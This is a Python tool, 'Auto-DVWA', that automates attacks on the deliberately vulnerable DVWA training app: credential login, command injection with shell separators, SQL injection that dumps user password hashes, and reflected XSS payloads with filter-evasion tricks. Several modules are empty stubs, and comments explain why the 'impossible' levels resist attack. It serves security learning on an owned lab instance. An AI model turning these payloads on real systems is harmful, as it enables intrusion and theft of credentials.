#!/usr/bin/env python3
"""
Auto-DVWA
---------
Automates exploitation of DVWA (Damn Vulnerable Web Application) vulnerability
modules — handling login, session management, and per-module attacks end to end.

For authorized security testing and learning only. Run this only against a
DVWA instance you own and control. Do not use against systems you don't have
explicit permission to test.
"""

import argparse
import re
import sys
import time
from shutil import get_terminal_size

import requests

try:
    from playwright.sync_api import sync_playwright

    PLAYWRIGHT_AVAILABLE = True
except ImportError:
    sync_playwright = None
    PLAYWRIGHT_AVAILABLE = False


class Color:
    RESET = "\033[0m"
    BOLD = "\033[1m"
    DIM = "\033[2m"
    RED = "\033[31m"
    GREEN = "\033[32m"
    YELLOW = "\033[33m"
    BLUE = "\033[34m"
    CYAN = "\033[36m"


MAX_WIDTH = 80

BANNER_ART = r"""

▄████▄ ▄▄ ▄▄ ▄▄▄▄▄▄ ▄▄▄      ████▄  ██  ██ ██     ██ ▄████▄
██▄▄██ ██ ██   ██  ██▀██ ▄▄▄ ██  ██ ██▄▄██ ██ ▄█▄ ██ ██▄▄██
██  ██ ▀███▀   ██  ▀███▀     ████▀   ▀██▀   ▀██▀██▀  ██  ██
"""

TAGLINE = "Automated DVWA Exploitation Toolkit"


class PrettyPrint:
    def __init__(self, color=None):
        self.color = sys.stdout.isatty() if color is None else color

    @staticmethod
    def _width():
        return min(get_terminal_size().columns, MAX_WIDTH)

    def _c(self, color, text):
        return f"{color}{text}{Color.RESET}" if self.color else text

    def info(self, msg):
        print(f"{self._c(Color.BLUE, '[•]')} {msg}")

    def success(self, msg):
        print(self._c(Color.GREEN, f"[✓] {msg}"))

    def error(self, msg):
        print(self._c(Color.RED, f"[✗] {msg}"), file=sys.stderr)

    def warn(self, msg):
        print(self._c(Color.YELLOW, f"[!] {msg}"), file=sys.stderr)

    def step(self, msg):
        print(f"{self._c(Color.CYAN, '[➜]')} {msg}")

    def section(self, title):
        line = "─" * self._width()
        print(self._c(Color.BOLD + Color.CYAN, f"\n{line}\n {title}\n{line}"))

    def banner(self):
        width = self._width()
        art = BANNER_ART.strip("\n").splitlines()
        art_width = max(len(line) for line in art)

        if width < art_width:
            print(self._c(Color.GREEN + Color.BOLD, "DVWA Toolkit".center(width)))
            return

        pad = " " * ((width - art_width) // 2)

        print()
        for line in art:
            print(self._c(Color.GREEN + Color.BOLD, pad + line))
        print()
        print(self._c(Color.DIM, TAGLINE.center(width)))
        print()


def _init_terminal():
    """Make unicode glyphs work on Windows consoles."""
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8")  # type: ignore[attr-defined]
        except (AttributeError, ValueError):
            pass


_init_terminal()
pretty_print = PrettyPrint()


def normalize_url(url):
    """Use 127.0.0.1 instead of localhost and drop any trailing slash."""
    return url.replace("://localhost", "://127.0.0.1").rstrip("/")


def get_csrf_token(session, url, page, optional=False):
    """Fetch page and return its CSRF user_token."""
    html = session.get(f"{url}/{page}").text
    m = re.search(r"name=['\"]user_token['\"]\s+value=['\"]([^'\"]+)['\"]", html)
    if not m:
        if optional:
            return None
        raise RuntimeError(f"No user_token found on {page} (not logged in?)")
    return m.group(1)


def login(url, username, password):
    """Log into DVWA and return a session."""
    s = requests.Session()

    s.post(
        f"{url}/login.php",
        data={
            "username": username,
            "password": password,
            "Login": "Login",
            "user_token": get_csrf_token(s, url, "login.php"),
        },
    )

    # Verify
    r = s.get(f"{url}/index.php")
    if r.url.rstrip("/").endswith("login.php"):
        raise RuntimeError(
            f"Login failed: session not authenticated. Cookies: {s.cookies.get_dict()}"
        )

    return s


def set_security(session, url, level):
    """Set DVWA's security level."""
    s = session

    r = s.post(
        f"{url}/security.php",
        data={
            "security": level,
            "seclev_submit": "Submit",
            "user_token": get_csrf_token(s, url, "security.php"),
        },
    )

    # Verify
    if f"Security level set to {level}" not in r.text:
        raise RuntimeError(f"Failed to set security level to {level!r}")

    return True


def brute_force(session, url, level, username, password):
    """Attempt to log into DVWA's Brute Force module with known credentials."""
    s = session

    if level == "low" or level == "medium":
        r = s.get(
            f"{url}/vulnerabilities/brute/?username={username}&password={password}&Login=Login"
        )
    elif level == "high":
        token = get_csrf_token(s, url, "vulnerabilities/brute/")
        r = s.get(
            f"{url}/vulnerabilities/brute/?username={username}&password={password}&Login=Login&user_token={token}"
        )
    elif level == "impossible":
        data = {
            "username": username,
            "password": password,
            "Login": "Login",
        }
        token = get_csrf_token(s, url, "vulnerabilities/brute/", optional=True)
        if token:
            data["user_token"] = token

        r = s.post(f"{url}/vulnerabilities/brute/", data=data)
    else:
        raise ValueError(f"Unknown level: {level!r}")

    # Verify
    return "Welcome to the password protected area" in r.text


def command_injection(session, url, level):
    """Execute command injection tests against DVWA's Command Execution module."""
    s = session

    if level == "low":
        data = {
            "ip": "127.0.0.1; echo Pwned",
            "Submit": "Submit",
        }
    elif level == "medium":
        data = {
            "ip": "127.0.0.1 & echo Pwned",
            "Submit": "Submit",
        }
    elif level == "high":
        data = {
            "ip": "127.0.0.1|echo Pwned",
            "Submit": "Submit",
        }
    elif level == "impossible":
        # Not exploitable at this level.
        #
        # Why it's safe:
        #   - Strict input format: the input is split on dots into exactly
        #     four parts, and each part must pass is_numeric().
        #   - Rebuilt target: the IP is reassembled from the validated parts
        #     rather than using the raw input, so shell metacharacters
        #     (; | & ` $ ( ) > <) never reach the command.
        #   - Anti-CSRF token: verified on every form submission.
        #
        # Reference implementation:
        # https://github.com/digininja/DVWA/blob/master/vulnerabilities/exec/source/impossible.php
        return False
    else:
        raise ValueError(f"Unknown level: {level!r}")

    r = s.post(f"{url}/vulnerabilities/exec/", data=data)

    # Verify
    return "Pwned" in r.text


def csrf(session, url, level):
    return False


def file_inclusion(session, url, level):
    return False


def file_upload(session, url, level):
    return False


def insecure_captcha(session, url, level):
    return False


def sqli(session, url, level):
    """Execute SQL injection tests against DVWA's SQL Injection module."""
    s = session

    if level == "low":
        payload = "' or 1=1#"
        r = s.get(
            f"{url}/vulnerabilities/sqli/", params={"id": payload, "Submit": "Submit"}
        )
    elif level == "medium":
        payload = "1 or 1=1 UNION SELECT user, password FROM users#"
        r = s.post(
            f"{url}/vulnerabilities/sqli/", data={"id": payload, "Submit": "Submit"}
        )
    elif level == "high":
        payload = "' UNION SELECT user, password FROM users#"
        s.post(
            f"{url}/vulnerabilities/sqli/session-input.php",
            data={"id": payload, "Submit": "Submit"},
        )
        r = s.get(f"{url}/vulnerabilities/sqli/")
    elif level == "impossible":
        # Not exploitable at this level.
        #
        # Why it's safe:
        #   - Prepared statement: the query uses a bound :id placeholder, so
        #     user input is never concatenated into the SQL string.
        #   - Typed binding: the value is bound as an integer
        #     (PDO::PARAM_INT / SQLITE3_INTEGER).
        #   - Input validation: is_numeric() rejects non-numeric input and
        #     intval() casts the rest to a real integer.
        #   - Anti-CSRF token: verified on every form submission.
        #
        # Reference implementation:
        # https://github.com/digininja/DVWA/blob/master/vulnerabilities/sqli/source/impossible.php
        return False
    else:
        raise ValueError(f"Unknown level: {level!r}")

    # Verify
    if level == "low":
        return "First name:" in r.text
    return bool(re.search(r"\b[a-f0-9]{32}\b", r.text))


def sqli_blind(session, url, level):
    return False


def weak_session_ids(session, url, level):
    return False


def xss_dom(session, url, level, browser):
    return False


def xss_reflected(session, url, level, browser):
    """Execute reflected cross-site scripting (XSS) tests against DVWA's Reflected XSS module."""
    s = session

    if level == "low":
        payload = "%3Cscript%3Edocument.write%28%22Pwned%22%29%3C%2Fscript%3E"
    elif level == "medium":
        payload = (
            "%3Cscr%3Cscript%3Eipt%3Edocument.write%28%22Pwned%22%29%3C%2Fscript%3E"
        )
    elif level == "high":
        payload = "%3Cimg+src%3Dx+onerror%3D%22document.write%28%27Pwned%27%29%22%3E"
    elif level == "impossible":
        # Not exploitable at this level.
        #
        # Why it's safe:
        #   - Output encoding: htmlspecialchars() converts <, >, ", ' and & into
        #     HTML entities before the input is echoed, so a payload like
        #     <script>...</script> is rendered as inert text, not parsed as markup.
        #   - Context is safe for the missed case: $name is placed inside a <pre>
        #     tag's text content (not an HTML attribute), so ENT_COMPAT's default
        #     behavior of leaving single quotes unescaped doesn't open a gap here.
        #
        # Reference implementation:
        # https://github.com/digininja/DVWA/blob/master/vulnerabilities/xss_r/source/impossible.php
        return False
    else:
        raise ValueError(f"Unknown level: {level!r}")

    context = browser.new_context()

    context.add_cookies(
        [{"name": c.name, "value": c.value, "url": url} for c in s.cookies]
    )

    page = context.new_page()
    page.goto(
        f"{url}/vulnerabilities/xss_r/?name={payload}",
        wait_until="commit",
        timeout=5000,
    )

    html = page.content()

    context.close()

    # Verify
    return "Pwned" in re.sub(r"<script\b[^>]*>.*?</script>", "", html, flags=re.DOTALL)


def xss_stored(session, url, level, browser):
    return False


def csp_bypass(session, url, level):
    return False


def javascript_attacks(session, url, level):
    return False


def authorisation_bypass(session, url, level):
    return False


def open_redirect(session, url, level):
    return False


def cryptography(session, url, level):
    return False


def api(session, url, level):
    return False


MODULES = {
    "brute_force": brute_force,
    "command_injection": command_injection,
    "csrf": csrf,
    "file_inclusion": file_inclusion,
    "file_upload": file_upload,
    "insecure_captcha": insecure_captcha,
    "sqli": sqli,
    "sqli_blind": sqli_blind,
    "weak_session_ids": weak_session_ids,
    "xss_dom": xss_dom,
    "xss_reflected": xss_reflected,
    "xss_stored": xss_stored,
    "csp_bypass": csp_bypass,
    "javascript_attacks": javascript_attacks,
    "authorisation_bypass": authorisation_bypass,
    "open_redirect": open_redirect,
    "cryptography": cryptography,
    "api": api,
}

BROWSER_MODULES = {"xss_dom", "xss_reflected", "xss_stored"}


def main():
    parser = argparse.ArgumentParser(
        description="Auto-DVWA — automated exploitation of DVWA vulnerability modules."
    )
    parser.add_argument("--url", help="Base URL of the DVWA instance")
    parser.add_argument("--username", help="DVWA login username", default="admin")
    parser.add_argument("--password", help="DVWA login password", default="password")
    parser.add_argument(
        "--security",
        choices=["low", "medium", "high", "impossible"],
        default="low",
        help="Target security level",
    )
    parser.add_argument(
        "--modules", help="Comma-separated module names. Omit to run all."
    )
    parser.add_argument(
        "--list-modules", action="store_true", help="List modules and exit"
    )
    args = parser.parse_args()

    pretty_print.banner()

    if args.list_modules:
        pretty_print.section("Available Modules")
        for name in MODULES:
            print(f"    {name}")
        sys.exit(0)

    if not args.url:
        pretty_print.error("--url is required.")
        sys.exit(1)

    args.url = normalize_url(args.url)

    pretty_print.section("Target")
    pretty_print.info(f"URL:      {args.url}")
    pretty_print.info(f"User:     {args.username}")
    pretty_print.info(f"Security: {args.security}")

    pretty_print.section("Authentication")
    pretty_print.step(f"Logging in as '{args.username}'")
    session = login(args.url, args.username, args.password)
    pretty_print.success(f"Login complete (PHPSESSID={session.cookies['PHPSESSID']})")

    pretty_print.step(f"Setting security level to '{args.security}'")
    set_security(session, args.url, args.security)
    pretty_print.success("Security level set")

    selected = (
        [m.strip() for m in args.modules.split(",")]
        if args.modules
        else list(MODULES.keys())
    )
    unknown = [m for m in selected if m not in MODULES]
    for name in unknown:
        pretty_print.error(f"Unknown module: {name}")
    selected = [m for m in selected if m in MODULES]

    # Playwright is an optional dependency: only the browser-based modules
    # need it. If it isn't installed, skip those specific modules rather
    # than forcing it on everyone who just wants requests-based modules.
    needs_browser = any(name in BROWSER_MODULES for name in selected)

    if needs_browser and sync_playwright is None:
        skipped = [name for name in selected if name in BROWSER_MODULES]
        pretty_print.warn(
            "Playwright is not installed; skipping browser-based module(s): "
            + ", ".join(skipped)
        )
        pretty_print.warn("Install with: pip install playwright && playwright install chromium")
        selected = [name for name in selected if name not in BROWSER_MODULES]
        needs_browser = False

    pretty_print.section(f"Running {len(selected)} Module(s)")
    results = {}

    def run_modules(browser):
        for name in selected:
            pretty_print.step(f"[{name}] starting")
            start = time.time()
            try:
                if name == "brute_force":
                    result = MODULES[name](
                        session, args.url, args.security, args.username, args.password
                    )
                elif name in BROWSER_MODULES:
                    result = MODULES[name](session, args.url, args.security, browser)
                else:
                    result = MODULES[name](session, args.url, args.security)
                elapsed = time.time() - start

                if result is False:
                    results[name] = ("FAILED", elapsed)
                    pretty_print.error(f"[{name}] failed")
                else:
                    results[name] = ("OK", elapsed)
                    pretty_print.success(f"[{name}] finished ({elapsed:.2f}s)")
            except Exception as exc:  # noqa: BLE001
                elapsed = time.time() - start
                results[name] = ("FAILED", elapsed)
                pretty_print.error(f"[{name}] failed: {exc}")

    if needs_browser and sync_playwright is not None:
        with sync_playwright() as p:
            browser = p.chromium.launch(headless=True)
            run_modules(browser)
            browser.close()
    else:
        run_modules(None)

    pretty_print.section("Summary")
    for name, (status, elapsed) in results.items():
        if status == "OK":
            color, marker = Color.GREEN, "✓"
        else:
            color, marker = Color.RED, "✗"
        print(f"  {color}[{marker}] {name:<22} {status:<8} {elapsed:.2f}s{Color.RESET}")

    if unknown:
        pretty_print.warn(f"{len(unknown)} module(s) skipped (unknown name)")

    print()
    pretty_print.success("Run complete.")


if __name__ == "__main__":
    main()
